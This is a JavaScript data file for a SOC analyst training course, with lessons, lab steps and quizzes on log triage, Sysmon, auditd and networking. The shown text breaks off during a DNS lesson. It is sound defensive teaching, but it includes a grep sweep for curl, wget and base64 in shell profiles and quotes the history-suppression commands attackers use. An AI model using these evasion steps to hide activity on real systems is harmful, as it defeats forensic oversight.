/* SOC Arena — course data
   One file, plain objects. Add lessons here and every page picks them up. */

const L = (t, kind, min, body) => ({ t, kind, min, body: body || null });

window.COURSE = {
  site: "SOC Arena",
  tagline: "SOC Analyst Course",
  version: "0.1",
  phases: [
    { id: 1, name: "Foundations", note: "How a SOC runs, your own lab, your own logs in a SIEM, and the networking and OS logging every alert is read from.", from: 1, to: 4 },
    { id: 2, name: "Tooling and detection", note: "Your own SIEM, SPL, Wazuh, ATT&CK, and writing detections that hold up.", from: 5, to: 9 },
    { id: 3, name: "Alert families", note: "The six alert types an L1 actually gets: phishing, network, web, Windows, Linux, malware.", from: 10, to: 15 },
    { id: 4, name: "IR and operations", note: "Running an incident, threat intel, hunting, and the paperwork that gets you trusted.", from: 16, to: 19 },
    { id: 5, name: "Capstone and readiness", note: "Two investigations under time pressure, then the interview and the portfolio.", from: 20, to: 22 }
  ],

  modules: [
    {
      num: 0, id: "m0", slug: "orientation", phase: 0, hours: 2,
      title: "Orientation and the diagnostic",
      blurb: "How the course works, what the gate is, and a 20-minute diagnostic that switches off the modules you can skip.",
      guide: "Two minutes here saves you two weeks later. The diagnostic is not a test, it is a shortcut.",
      lessons: [
        L("How this course runs", "Reading", 8, [
          { p: "Every module has the same shape: lessons, one practical, one test. The test gates the next module, so nothing later assumes something earlier you skipped." },
          { p: "The whole course is built on one idea: you learn an alert by reading the log that produced it, then reproducing it yourself. Reading only gets you the vocabulary." },
          { callout: { eyebrow: "The one thing to remember", p: "Nothing here is passive. Every module ends with you doing the thing on your own machine." } },
          { h: "The three habits" },
          { ul: ["One notes file per module. Not per lesson, per module.", "One screenshot folder per module, numbered in the order you took them.", "Whenever something breaks, write one line: what I expected, what happened. That line is the bug report and the memory."] },
          { p: "The practicals assume one Windows laptop with 16 GB of RAM and no paid subscriptions. If a tool wants a licence, the course either replaces it with a free one or shows the workaround." },
          { callout: { eyebrow: "Safety rule", p: "No live malware on your machine at any point. Attack practicals run only inside a host-only network, and every VM gets a clean snapshot before you touch it." } }
        ]),
        L("The tool list, in install order", "Reading", 7, [
          { p: "You install eight things across the whole course, and only two of them in the first week: VirtualBox and Splunk Enterprise Free." },
          { ul: ["M1: VirtualBox, Splunk Free, Ubuntu Server, Windows 11 evaluation.", "M2: Sysmon with the SwiftOnSecurity config.", "M4 and M11: Wireshark.", "M7: Wazuh all-in-one.", "M9: Sigma and sigmatools.", "M10 and M15: free accounts on VirusTotal, urlscan.io and Hybrid Analysis."] },
          { p: "Nothing on that list costs money. Splunk Free caps you at 500 MB a day and no alerting, which is exactly enough for search practice, and Wazuh is the thing that actually alerts on your laptop." }
        ]),
        L("Take the diagnostic", "Practice", 20, [
          { p: "Twenty minutes, four areas: networking, Windows, Linux, and the command line. It scores you per area and switches off the modules you can prove you already know." },
          { p: "Anything it flags comes with a refresher of 10 to 30 minutes, taken just before the module that needs it. Not all at the front, where you would forget it." },
          { callout: { eyebrow: "How to take it", p: "Answer what you actually know, not what you half-remember. A wrong guess here costs you a module you needed." } }
        ])
      ],
      practical: {
        slug: "diagnostic", title: "The 20-minute diagnostic", min: 20, xp: 120,
        brief: "Four short sections. Answer honestly, then the course switches off what you can skip and links the refreshers you need.",
        steps: [
          { t: "Networking", s: "Ports, DNS, what a 5-tuple is" },
          { t: "Windows", s: "Event log basics, processes, services" },
          { t: "Linux", s: "Permissions, logs, process control" },
          { t: "Command line", s: "Find a file, read a log, filter output" }
        ],
        terminal: "$ course diagnostic --start\n> section 1 of 4: networking\n> 6 questions, no timer, no penalty for 'not sure'\n\n# the result sets your track:\n# any area above 80% switches off the refresher\n# any area below 50% unlocks a refresher before the module",
        good: "A track list that says, per module, take it or skip test it. Keep that list, it is your plan for week one.",
        hint: "If you are not sure about an answer, pick 'not sure'. The diagnostic is the only place in this course where 'not sure' is the useful answer."
      },
      test: { count: 0, pass: 80, questions: [] }
    },

    {
      num: 1, id: "m1", slug: "inside-the-soc", phase: 1, hours: 8,
      title: "Inside the SOC, your lab, and your first search",
      blurb: "What a shift actually looks like, then you build the lab and put your own logs into a SIEM on day one.",
      guide: "Two hours of setup, then you never set anything up again. Nothing here you can't undo with a snapshot.",
      lessons: [
        L("What a SOC actually does", "Reading", 10, [
          { p: "A security operations centre is a room full of people whose job is to notice. Everything else, the tools, the dashboards, the escalation matrix, exists to make noticing faster and to make the noticing provable afterwards." },
          { p: "The work is not hunting hackers all day. It is a queue of alerts, each one already generated by a rule somebody wrote, and your job is to decide in a few minutes whether this one is real, and if it is, who needs to know and how fast." },
          { h: "The tiers" },
          { ul: ["<strong>L1 triage.</strong> Takes the queue. Decides true or false positive, gathers the context, escalates or closes. This is the job you are training for.", "<strong>L2 investigation.</strong> Takes escalations. Goes deeper, correlates across sources, decides containment with the client or the IT team.", "<strong>L3 and detection engineering.</strong> Writes the rules, hunts, and fixes the things that made L1 slow."] },
          { p: "The number that matters most at L1 is time to detect. An alert that sits in the queue for six hours is worth much less than the same alert handled in ten minutes, and most of that difference is process, not skill." },
          { callout: { eyebrow: "The one thing to remember", p: "An L1 is judged on the quality of the decision and the note that explains it, not on how clever the investigation was." } }
        ]),
        L("Tiers, escalation and the ticket", "Reading", 10, [
          { p: "Every alert becomes a ticket, and the ticket is the product. A ticket that says 'suspicious login, escalated' is useless to the person who picks it up next. One that says what happened, what you checked, what you ruled out and what you could not, is the whole job done." },
          { h: "What goes in a triage note" },
          { ul: ["What triggered it, in one line, with the rule name.", "What the evidence says: the actual log lines, the host, the user, the time.", "What you checked and ruled out.", "What you could not check, and why.", "The verdict: benign, suspicious, malicious, and the severity."] },
          { p: "Severity drives the SLA. A critical alert in a 15-minute SLA is not more urgent because the word is scarier, it is urgent because the damage is already happening. Learn the matrix your SOC uses and follow it, even when you disagree." },
          { callout: { eyebrow: "Rule of thumb", p: "If your note cannot be understood by someone who was not there, it is not finished." } }
        ]),
        L("What a shift looks like, hour by hour", "Reading", 8, [
          { p: "Shifts run 24/7 in most SOCs, which means handover is a real skill. The outgoing analyst tells the incoming one what is still open, what is expected to fire, and what is being watched but not yet escalated." },
          { ul: ["Start of shift: read the handover, check the queue, check the open tickets.", "Through the shift: work the queue oldest-first inside SLA, newest-first if volume is spiking.", "End of shift: write the handover. Open tickets, anything unusual, anything you changed."] },
          { p: "Two metrics you will hear constantly: MTTD, mean time to detect, and MTTR, mean time to respond. Both are measured from the moment the event happened, not from the moment the alert fired, which is why collection latency matters so much." }
        ]),
        L("Build the lab", "Practice", 20, [
          { p: "Three machines: an Ubuntu Server for the SIEM work later, a Windows 11 evaluation as the endpoint you monitor, and your own laptop as the analyst station. All of it inside VirtualBox, all of it on a host-only network." },
          { p: "Host-only means the VMs can talk to each other and to your laptop, and cannot reach the internet. That single setting is what keeps a lab a lab: nothing you run in here can reach a system you do not own." },
          { code: "# in VirtualBox, for every VM:\nSettings > Network > Adapter 1 > Attached to: Host-only Adapter\n\n# then, before you do anything else:\nMachine > Take Snapshot > name it 'clean'" },
          { callout: { eyebrow: "Snapshot before anything", p: "A clean snapshot is the difference between a broken lab and a broken evening. Take one now, and again before every practical that changes the lab." } }
        ]),
        L("Prove the lab is isolated", "Practice", 8, [
          { p: "Before you trust the lab, prove it cannot reach the internet. From inside each VM, try to resolve a name and ping an outside address." },
          { code: "$ ping -c 2 8.8.8.8\nconnect: Network is unreachable\n\n$ nslookup example.com\n;; connection timed out; no servers could be reached" },
          { p: "Unreachable is the correct answer. If you get replies, the VM is on NAT or bridged, and anything you run in here could reach a system you do not own." }
        ]),
        L("Your own logs in Splunk", "Practice", 15, [
          { p: "This is the day-one win. Install Splunk Enterprise Free on the Windows host, add the local Windows event log as an input, then search for the logons you made on your own machine in the last hour." },
          { code: "$ index=main source=\"WinEventLog:Security\" EventCode=4624\n| stats count by Account_Name, Logon_Type\n| sort -count" },
          { p: "You will see your own account, and a logon type you can look up. That is the whole loop: an event happened, a collector wrote it down, and a search found it. Every alert you triage for the rest of your career is that same loop with a rule attached." },
          { callout: { eyebrow: "What success looks like", p: "A table of your own logons, from your own machine, in your own SIEM. Screenshot it. It is the first artefact in your portfolio." } }
        ]),
        L("The note a manager can read", "Reading", 10, [
          { p: "Take the search you just ran and write it up the way a ticket expects. Then read it back as if you were the L2 picking it up cold." },
          { p: "The test is simple: could someone else reproduce your search from the note alone? If the note says 'checked logons' it cannot. If it carries the exact query, the time range and the index, it can." },
          { callout: { eyebrow: "Portfolio", p: "This write-up is artefact one. Keep it in a folder called portfolio, you will need six of them by M22." } }
        ])
      ],
      practical: {
        slug: "build-the-lab", title: "Build the lab, then search your own logs", min: 75, xp: 200,
        brief: "VirtualBox, three VMs, a host-only network and a clean snapshot. Then Splunk on the host, your own Security log onboarded, and one search that finds the logons you just made.",
        steps: [
          { t: "Install VirtualBox and create the host-only network", s: "File > Host Network Manager" },
          { t: "Build the two VMs", s: "Ubuntu Server, Windows 11 eval" },
          { t: "Prove isolation, then snapshot", s: "No internet from inside any VM" },
          { t: "Install Splunk Free on the Windows host", s: "500 MB a day, no licence key" },
          { t: "Onboard the Security log and run the search", s: "4624 by user and logon type" }
        ],
        terminal: "$ VBoxManage list vms\n\"ubuntu-server\"  {a91f...}\n\"ubuntu-siem\"    {b02c...}\n\"win11-victim\"   {c13d...}\n\n$ VBoxManage list hostonlyifs | findstr /i \"Name IPAddress\"\nName:            VirtualBox Host-Only Ethernet Adapter\nIPAddress:       192.168.56.1\n\n# inside each VM, after setting the host-only adapter:\n$ ping -c 2 8.8.8.8\nconnect: Network is unreachable        <-- correct\n\n# then in Splunk, on the host:\nindex=main source=\"WinEventLog:Security\" EventCode=4624\n| stats count by Account_Name, Logon_Type\n| sort -count",
        good: "A VM list with three machines on the host-only adapter, a snapshot called clean, and a Splunk search that returns your own logons with a logon type you can explain. Screenshot the search, keep the query in your notes.",
        hint: "If Splunk shows no results, check the input is pointing at the Security channel and that you are searching the right index. Nine times out of ten it is the index."
      },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "SOC basics", q: "What is the main job of an L1 analyst?", opts: ["Writing detection rules", "Triaging the alert queue and deciding true or false positive", "Managing firewalls", "Reverse engineering malware"], a: 1, why: "L1 owns the queue: decide, document, escalate or close. Rules are detection engineering, firewalls are network ops." },
          { cat: "SOC basics", q: "Which pair of metrics does a SOC usually report to management?", opts: ["MTTD and MTTR", "CPU and RAM", "Alerts and tickets", "CVSS and EPSS"], a: 0, why: "Mean time to detect and mean time to respond. Both are measured from when the event happened, not when the alert fired." },
          { cat: "Tickets", q: "A triage note is finished when...", opts: ["the alert is closed", "the manager signs it off", "someone who was not there can understand and reproduce it", "the severity is set to critical"], a: 2, why: "The note is the product. If it cannot be picked up cold, it is not done." },
          { cat: "Lab", q: "Why does every lab practical run on a host-only adapter?", opts: ["It is faster", "The VMs cannot reach the internet or anything you do not own", "It saves disk space", "It avoids licence checks"], a: 1, why: "Host-only isolates the lab. If a VM can reach the internet, work in the lab can touch systems you do not own." },
          { cat: "Lab", q: "When should you take the clean snapshot?", opts: ["After installing all the tools", "Before installing anything, and again before each attack", "Only when something breaks", "Never, snapshots waste disk"], a: 1, why: "Snapshot before you touch it. Rolling back to a known-good state is the whole point." },
          { cat: "Splunk", q: "A firewall sends logs every 15 minutes, but your detection needs them within 60 seconds. What is the problem?", opts: ["The detection rule is too slow", "Collection latency, not detection logic", "The firewall clock is wrong", "Nothing, the SIEM reorders events"], a: 1, why: "Detection cannot be faster than collection. This is the same lesson the whole course keeps returning to." },
          { cat: "Windows", q: "Which event ID records a successful logon?", opts: ["4625", "4624", "4688", "7045"], a: 1, why: "4624 is success, 4625 is failure, 4688 is a new process, 7045 is a new service." },
          { cat: "Windows", q: "Logon type 3 means what?", opts: ["Interactive at the console", "Network, such as an SMB connection", "Remote desktop", "Service startup"], a: 1, why: "Type 2 is console, 3 is network, 10 is RDP, 5 is a service." },
          { cat: "Process", q: "The alert queue is at 40 and rising. What is the right order?", opts: ["Newest first, always", "Oldest first inside SLA, and tell your lead the queue is growing", "Work the easiest ones first", "Close the low severity ones unread"], a: 1, why: "SLA order plus escalation of the volume problem. Closing unread is how real incidents get missed." },
          { cat: "Tickets", q: "You cannot check something the ticket needs. What goes in the note?", opts: ["Nothing, keep it short", "That you could not check it, and why", "A guess presented as fact", "A request for someone else to do your job"], a: 1, why: "An honest gap is information. A silent gap is a trap for the next analyst." }
        ]
      }
    },

    {
      num: 2, id: "m2", slug: "windows-logging", phase: 1, hours: 8,
      title: "Windows logging and Sysmon",
      blurb: "Process trees, the event IDs you will live in, and Sysmon installed with a real config. This is where most Windows alerts come from.",
      guide: "Eight hours, and half of it is you generating events on purpose so you recognise them later.",
      lessons: [
        L("Process trees and why they matter", "Reading", 11, [
          { p: "A process tree is the parent-child relationship between programs. It is the cheapest context you get: <em>winword.exe</em> spawning PowerShell is the alert, not the PowerShell itself." },
          { p: "Sysmon event 1 records every process creation with the parent, the command line and the user. That one event type answers more L1 questions than any other." }
        ]),
        L("The event IDs you will live in", "Reading", 12, [
          { p: "4624 success, 4625 failure, 4672 special privileges, 4688 new process, 4720 user created, 7045 new service, 1102 log cleared, 4698 scheduled task created." },
          { p: "Learn these eight by heart. Everything else you can look up." }
        ]),
        L("Logon types 2, 3 and 10", "Reading", 8, [
          { p: "Type 2 is at the keyboard, 3 is over the network, 10 is remote desktop. A type 3 logon from a workstation to another workstation is worth a second look." }
        ]),
        L("Sysmon and the SwiftOnSecurity config", "Practice", 14, [
          { p: "Sysmon adds the telemetry Windows leaves out: command lines, hashes, network connections, file creates, registry changes." },
          { code: "sysmon64.exe -accepteula -i sysmonconfig-export.xml" }
        ]),
        L("Generate the events yourself", "Practice", 15, [
          { p: "Create a user, a service, a scheduled task, and run encoded PowerShell. Then find each one with Get-WinEvent, then again in Splunk." }
        ]),
        L("Reading process ancestry", "Reading", 10, [
          { p: "The chain from a document to a shell is the story of the intrusion. Read it bottom-up: what started, what started that, and does the chain make sense for this user at this hour." }
        ])
      ],
      practical: {
        slug: "sysmon-events", title: "Install Sysmon and catch yourself", min: 80, xp: 200,
        brief: "Install Sysmon with the SwiftOnSecurity config, generate four events on purpose, find each with Get-WinEvent, then find the same four in Splunk.",
        steps: [
          { t: "Install Sysmon with the config", s: "One command, elevated" },
          { t: "Create a user, a service, a task", s: "And run encoded PowerShell" },
          { t: "Find all four in Get-WinEvent", s: "By event ID and by time" },
          { t: "Find the same four in Splunk", s: "Sysmon sourcetype" }
        ],
        terminal: "PS> Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; ID=1} -MaxEvents 5 |\n      Select-Object TimeCreated, @{n='Image';e={$_.Properties[4].Value}}\n\nTimeCreated          Image\n-----------          -----\n01/01 09:14:22      C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\n01/01 09:12:03      C:\\Windows\\System32\\net.exe",
        good: "Four event IDs in your notes with the exact command that produced each, and the same four visible in Splunk.",
        hint: "If Sysmon events are missing from Splunk, the input is usually pointed at the wrong channel. It is the Operational log, not Security."
      },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Event IDs", q: "Which event ID records a new service being installed?", opts: ["4624", "4688", "7045", "1102"], a: 2, why: "7045 is a service installed. It is one of the most reliable persistence signals on Windows." },
          { cat: "Event IDs", q: "Event 1102 means what?", opts: ["A user was created", "The security log was cleared", "A scheduled task ran", "A logon failed"], a: 1, why: "1102 is the audit log being cleared, which is almost always worth escalating on a workstation." },
          { cat: "Event IDs", q: "Which event records process creation in the Security log?", opts: ["4688", "4625", "4672", "4720"], a: 0, why: "4688. It only carries command lines if audit policy enables it, which is why Sysmon event 1 is preferred." },
          { cat: "Logon types", q: "Logon type 10 is what?", opts: ["Console logon", "Network logon", "Remote desktop", "Service logon"], a: 2, why: "Type 2 console, 3 network, 5 service, 10 RDP." },
          { cat: "Logon types", q: "A type 3 logon from one workstation to another, at 3am, is worth checking because...", opts: ["type 3 is always malicious", "it is lateral movement or file share access, and the timing is unusual", "it means RDP", "it is a service account only"], a: 1, why: "Network logons are normal in a domain, but workstation-to-workstation at 3am is the shape of lateral movement." },
          { cat: "Sysmon", q: "Which Sysmon event shows the parent process of a new process?", opts: ["Event 3", "Event 7", "Event 1", "Event 11"], a: 2, why: "Event 1 (process create) includes both the image and the parent image, which is what makes process trees readable." },
          { cat: "Sysmon", q: "Why use the SwiftOnSecurity config rather than Sysmon defaults?", opts: ["It is required by Windows", "It enables the events that matter for detection and filters noise", "It disables logging", "It is the only signed config"], a: 1, why: "Defaults miss command lines and network events. The community config turns on what detections need." },
          { cat: "Process trees", q: "winword.exe spawning powershell.exe is suspicious because...", opts: ["Word never uses PowerShell", "Office documents with macros are a common initial access route, and PowerShell is the payload", "PowerShell is always malicious", "Word should run as SYSTEM"], a: 1, why: "The parent-child pair is the alert. A document process should not be launching a shell." },
          { cat: "Process trees", q: "Which chain is the clearest hands-on-keyboard intrusion?", opts: ["explorer.exe -> chrome.exe", "services.exe -> svchost.exe", "winword.exe -> powershell.exe -enc ...", "svchost.exe -> lsass.exe"], a: 2, why: "A document launching an encoded PowerShell command is the classic malicious chain." },
          { cat: "Telemetry", q: "Sysmon is not running and only the Security log is collected. What can you still detect?", opts: ["Nothing", "Logons, privilege use, account changes, service installs", "Network connections", "File creation"], a: 1, why: "The Security log covers authentication and account events. Command lines, network connections and file creates need Sysmon." }
        ]
      }
    },

        {
      num: 3, id: "m3", slug: "linux-logging", phase: 1, hours: 8,
      title: "Linux logging and auditd",
      blurb: "auth.log, journald and auditd, plus the log lines for brute force, privilege escalation and persistence.",
      guide: "The Linux module is mostly reading. The practical is where it sticks.",
      lessons: [
        L("Where Linux writes things down", "Reading", 11, [
          { p: "A Linux box writes to three places, and knowing which one holds the answer is most of the skill. <strong>auth.log</strong> (or secure on Red Hat family) holds authentication: logins, sudo, sshd, cron sessions. <strong>syslog</strong> holds the general chatter: services starting, kernel messages, mail. <strong>journald</strong> holds everything systemd touches, in binary, queried with journalctl." },
          { p: "The same event can appear in two of them. A failed SSH login shows in auth.log as an sshd line and in journald under the ssh service. That is not duplication for its own sake: auth.log is the human-readable trail, journald keeps the metadata, including which unit produced the line." },
          { code: "# the three places, in order of usefulness for triage\n/var/log/auth.log        # who got in, who tried, who used sudo\n/var/log/syslog          # services, kernel, everything else\njournalctl -u ssh        # the same auth events, with unit context\njournalctl --since \"1 hour ago\" -p err   # only errors, last hour" },
          { callout: { eyebrow: "The one thing to remember", p: "auth.log answers 'who got in'. journald answers 'what was running when it happened'. You usually need both." } },
          { p: "Rotation matters. logrotate renames auth.log to auth.log.1 and starts a fresh file, so an event from yesterday is in auth.log.1 and a search of auth.log alone will look like nothing happened. Check the rotation before you conclude a log is empty." }
        ]),
        L("Users, sudo and permissions", "Reading", 12, [
          { p: "Every Linux alert is a permissions question underneath. Who is this account, what can it do, and did it do something it should not be able to." },
          { ul: ["<strong>/etc/passwd</strong> lists accounts, their UID and their shell. A UID of 0 is root, whatever the name says.", "<strong>/etc/shadow</strong> holds password hashes and is readable only by root.", "<strong>/etc/sudoers</strong> and <strong>/etc/sudoers.d/</strong> decide who may run what as whom.", "<strong>SUID bits</strong> let a normal user run a binary as its owner. A new SUID binary in a writable directory is a red flag."] },
          { p: "When you triage, the useful question is not 'is this user suspicious' but 'did this user gain a capability they did not have yesterday'. A new account in /etc/passwd with UID 0 is the loudest version of that." },
          { code: "# the three commands that answer most of it\nawk -F: '$3==0 {print $1}' /etc/passwd     # every root-equivalent account\ngrep -v nologin /etc/passwd | grep -v false   # accounts that can log in\nsudo -l -U saeid                            # what one user may run" },
          { callout: { eyebrow: "Triage habit", p: "Read the sudo line, not just the command. `saeid : TTY=pts/0 ; COMMAND=/bin/bash` tells you a human got an interactive root shell, which is a different alert from a scripted `COMMAND=/usr/bin/apt`." } }
        ]),
        L("auditd rules that earn their keep", "Reading", 11, [
          { p: "auth.log tells you someone authenticated. auditd tells you what the kernel saw them do: file opens, execs, permission changes, syscalls. It is the difference between 'root logged in' and 'root read /etc/shadow and then executed curl'." },
          { p: "You do not audit everything. You audit the small set of things where the answer must exist later: privilege changes, executions of shells by service accounts, writes to key files, and the loading of kernel modules." },
          { code: "# /etc/audit/rules.d/soc.rules — four rules that cover most L1 questions\n-w /etc/passwd -p wa -k identity          # any write to the account file\n-w /etc/sudoers -p wa -k privilege        # any change to sudo rights\n-a always,exit -F arch=b64 -S execve -F euid=0 -k root_exec   # everything root runs\n-w /etc/ssh/sshd_config -p wa -k ssh_config" },
          { p: "Then ausearch reads it back. <em>-k</em> is the key you assigned, so <code>ausearch -k identity</code> returns every write to /etc/passwd with the user, the time and the process. That is a finding you can put in a ticket." },
          { callout: { eyebrow: "Cost", p: "auditd is cheap until it is not. Auditing every execve on a busy server will fill the disk and slow it down. Start with the four keys above and add only when a question has no other source." } }
        ]),
        L("Why bash history lies", "Reading", 8, [
          { p: "~/.bash_history feels like a confession and is actually a hint. It is per-shell, written on exit, and trivially edited. Attackers run <code>unset HISTFILE</code> or <code>export HISTSIZE=0</code> and the file simply stops growing." },
          { ul: ["History is written when the shell exits, so a killed shell writes nothing.", "Two shells open at once overwrite each other's lines.", "The file is owned by the user, so the user can rewrite it.", "Commands run through a script or a non-interactive shell are often never recorded."] },
          { p: "Use history to build a hypothesis, then confirm it against auditd, process accounting, or the network. A gap in history where a shell was definitely open is itself evidence." }
        ]),
        L("A brute force, in three log lines", "Reading", 12, [
          { p: "This is the shape of the most common Linux alert you will ever triage. Five failed passwords, then a success, then a sudo. Read it as one story, not three events." },
          { code: "Jan  1 10:02:11 ubuntu sshd[1042]: Failed password for invalid user admin from 192.168.56.20 port 44210 ssh2\nJan  1 10:02:19 ubuntu sshd[1042]: Accepted password for saeid from 192.168.56.20 port 44218 ssh2\nJan  1 10:02:31 ubuntu sudo:    saeid : TTY=pts/0 ; PWD=/home/saeid ; USER=root ; COMMAND=/bin/bash" },
          { p: "Three questions decide the verdict. Did the failures and the success come from the same address? Was the successful account one that exists and should be logging in from there? Did the sudo happen within seconds of the login, which suggests the attacker already knew the password?" },
          { callout: { eyebrow: "The pattern that matters", p: "Failures followed by a success from the same source is a compromise, not noise. The escalation that follows tells you how far it got." } },
          { p: "The 'invalid user' line is also information: it means the attacker guessed an account name that does not exist. A run of invalid users followed by a valid one means the account list was being enumerated before the password attack started." }
        ]),
        L("Persistence: cron, systemd, keys", "Reading", 11, [
          { p: "Once an attacker is in, they want to stay. On Linux there are four places they almost always use, and each leaves a different fingerprint." },
          { ul: ["<strong>cron</strong>: a line in /var/spool/cron/crontabs/<user> or /etc/cron.d. Look for base64, curl piping to bash, or an interval of every minute.", "<strong>systemd</strong>: a unit in /etc/systemd/system that runs a script at boot. Look for units created around the intrusion time with no package behind them.", "<strong>authorized_keys</strong>: a new public key in ~/.ssh, which gives access without a password and survives password resets.", "<strong>shell profiles</strong>: a line added to ~/.bashrc or /etc/profile.d that runs on every login."] },
          { code: "# the fast sweep after any suspected compromise\ncrontab -l -u root; ls -la /etc/cron.d /var/spool/cron/crontabs\nsystemctl list-unit-files --state=enabled | tail -20\nfind /home -name authorized_keys -newermt \"-7 days\" -exec ls -l {} \\;\ngrep -rn \"curl\\|wget\\|base64\" /etc/profile.d ~/.bashrc 2>/dev/null" },
          { callout: { eyebrow: "For the report", p: "Persistence is what makes an incident a report rather than an alert. Note what was planted, where, and how you removed it, and keep the file contents as evidence." } }
        ])
      ],
      practical: {
        slug: "linux-logs", title: "Break into your own Ubuntu box", min: 75, xp: 200,
        brief: "SSH in, fail logins on purpose, sudo, plant a cron job and a systemd unit, then read it all back with journalctl and ausearch.",
        steps: [
          { t: "SSH in and fail five logins", s: "Watch auth.log" },
          { t: "Escalate with sudo", s: "Find the sudo line" },
          { t: "Plant a cron job and a unit", s: "Two persistence hooks" },
          { t: "Read it back with ausearch", s: "And journalctl" }
        ],
        terminal: "$ sudo tail -f /var/log/auth.log\nJan  1 10:02:11 ubuntu sshd[1042]: Failed password for invalid user admin from 192.168.56.20\nJan  1 10:02:19 ubuntu sshd[1042]: Accepted password for saeid from 192.168.56.20\nJan  1 10:02:31 ubuntu sudo:    saeid : TTY=pts/0 ; COMMAND=/bin/bash\n\n$ sudo ausearch -k identity --start today | tail -5\ntype=SYSCALL msg=audit(1767258141.211:88): arch=c000003e syscall=257 success=yes \\\n  exe=\"/usr/sbin/useradd\" key=\"identity\"",
        good: "A journalctl excerpt showing the failed logins, the success, the sudo, and both persistence hooks with timestamps.",
        hint: "ausearch needs the audit rules loaded first. If ausearch returns nothing, check auditctl -l before you assume the rule failed."
      },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Logs", q: "Where do you look first for a failed SSH login?", opts: ["/var/log/syslog only", "/var/log/auth.log", "dmesg", "/var/log/kern.log"], a: 1, why: "auth.log holds authentication events: sshd, sudo, cron sessions. syslog also carries some of it, but auth.log is the dedicated trail." },
          { cat: "Logs", q: "An event from yesterday is missing from auth.log. Most likely reason?", opts: ["It was deleted by an attacker", "logrotate moved it to auth.log.1", "journald dropped it", "auth.log only keeps a day"], a: 1, why: "Rotation renames the file. Check auth.log.1 and the rotated set before concluding anything was deleted." },
          { cat: "Users", q: "Which command lists every account with root privileges by UID?", opts: ["cat /etc/shadow", "awk -F: '$3==0 {print $1}' /etc/passwd", "whoami", "lastlog"], a: 1, why: "UID 0 is root regardless of the account name. That awk is the fastest way to spot a hidden root-equivalent account." },
          { cat: "Users", q: "A new account appears with UID 0 and a valid shell. What is it?", opts: ["Normal service account", "A backdoor that gives root access", "A misconfiguration with no security impact", "A package install artefact"], a: 1, why: "UID 0 plus a login shell means anyone who authenticates as that name is root." },
          { cat: "auditd", q: "What does the -k flag do in an audit rule?", opts: ["Encrypts the rule", "Tags matching events with a key you can search with ausearch", "Kills the process", "Sets the rule priority"], a: 1, why: "-k gives the rule a searchable key. ausearch -k <key> returns every event that rule matched." },
          { cat: "auditd", q: "Why not audit every execve on a busy server?", opts: ["It is not supported", "Volume and disk cost, and it slows the host", "It breaks sudo", "It cannot be searched"], a: 1, why: "auditd is cheap until volume turns it expensive. Audit the behaviours that answer real questions." },
          { cat: "History", q: "A shell shows no commands in ~/.bash_history. What does that prove?", opts: ["The attacker ran nothing", "Only that history is unreliable, confirm with auditd or process data", "The user was not logged in", "The file was deleted"], a: 1, why: "History is per-shell, written on exit, and easy to suppress. Absence is a hint, not evidence." },
          { cat: "Triage", q: "Five failed logins followed by a success from the same IP means what?", opts: ["Normal user error", "Likely compromise, treat it as an incident until disproven", "A scanner only", "Nothing, failures reset the count"], a: 1, why: "Failures then a success from one source is the brute-force pattern that succeeded. Escalate and check what happened next." },
          { cat: "Triage", q: "Which sudo line is more concerning?", opts: ["COMMAND=/usr/bin/apt update", "COMMAND=/bin/bash", "COMMAND=/usr/bin/systemctl status nginx", "COMMAND=/usr/bin/ls"], a: 1, why: "An interactive root shell hands over full control. The others are single, scoped commands." },
          { cat: "Persistence", q: "Which of these gives an attacker password-less access that survives a password reset?", opts: ["A cron job", "A public key in ~/.ssh/authorized_keys", "A systemd unit", "A line in .bashrc"], a: 1, why: "Keys are independent of passwords. A reset does not remove them, which is why they are checked after every suspected compromise." }
        ]
      }
    },

    {
      num: 4, id: "m4", slug: "networking-for-defenders", phase: 1, hours: 8,
      title: "Networking for defenders",
      blurb: "The 5-tuple, DNS, TLS and the data ladder. Taught after your own logs, so every concept lands on something you have seen.",
      guide: "You already know some of this. Take the skip test if you can read a 5-tuple without thinking.",
      lessons: [
        L("The 5-tuple", "Reading", 11, [
          { p: "Source IP, source port, destination IP, destination port, protocol. Five values that identify one conversation. Almost every network alert you will triage is a question about a 5-tuple: is this one normal for this host." },
          { p: "The important asymmetry is the port. The destination port is a service (443 is HTTPS, 53 is DNS, 3389 is RDP). The source port is chosen by the client, usually high and random, and means nothing on its own. So when you read a firewall log, read the destination port as the service and the source port as a serial number for that conversation." },
          { code: "# the same session, seen three ways\nfirewall:  10.0.4.19:51422 -> 142.250.183.4:443   allow\nnetstat:   10.0.4.19:51422 ESTABLISHED 142.250.183.4:443\nsysmon 3:  10.0.4.19:51422 -> 142.250.183.4:443   chrome.exe" },
          { callout: { eyebrow: "The one thing to remember", p: "Isolate first, interpret second. Write the 5-tuple down before you decide whether it is suspicious, or the noise will decide for you." } },
          { p: "Direction matters too. A host that opens 400 connections to one address in a minute is a different story from one address opening 400 to a host. The tuple tells you which way round it is." }
        ]),
        L("The handshake, as a log line", "Reading", 11, [
          { p: "A TCP connection opens with three packets: SYN, SYN-ACK, ACK. When a sensor writes that down, you get the evidence of who started the conversation and who answered." },
          { ul: ["<strong>SYN then SYN-ACK</strong>: the service is listening and answered. A real connection.", "<strong>SYN then RST</strong>: the port is closed. The host is alive, nothing is listening there.", "<strong>SYN with no reply</strong>: something dropped it, usually a firewall, or the host is down."] },
          { p: "A run of SYNs from one source across many destination ports, with RSTs coming back, is a port scan. A run with no replies at all is a scan that a firewall absorbed, which is still worth knowing about: someone is looking." },
          { code: "# a scan, in tshark terms\ntshark -r scan.pcapng -Y \"tcp.flags.syn==1 && tcp.flags.ack==0\" \\\n  -T fields -e ip.src -e tcp.dstport | sort | uniq -c | sort -rn | head\n  47  192.168.56.20  22\n  47  192.168.56.20  80\n  47  192.168.56.20  443" },
          { callout: { eyebrow: "Why defenders care", p: "A half-open connection is the cheapest evidence of intent you will ever get. No payload, no malware, just a host asking for doors." } }
        ]),
        L("DNS and what it leaks", "Reading", 10, [
          { p: "Before almost any connection there is a name lookup. That makes DNS the quietest place to watch, and the quietest place to hide." },
          { p: "The resolution path matters: client asks its resolver, the resolver walks from the root down, the answer comes back and is cached for its TTL. Most enterprise DNS logs are from the resolver, not the client, which means you see the query but not always who asked." },
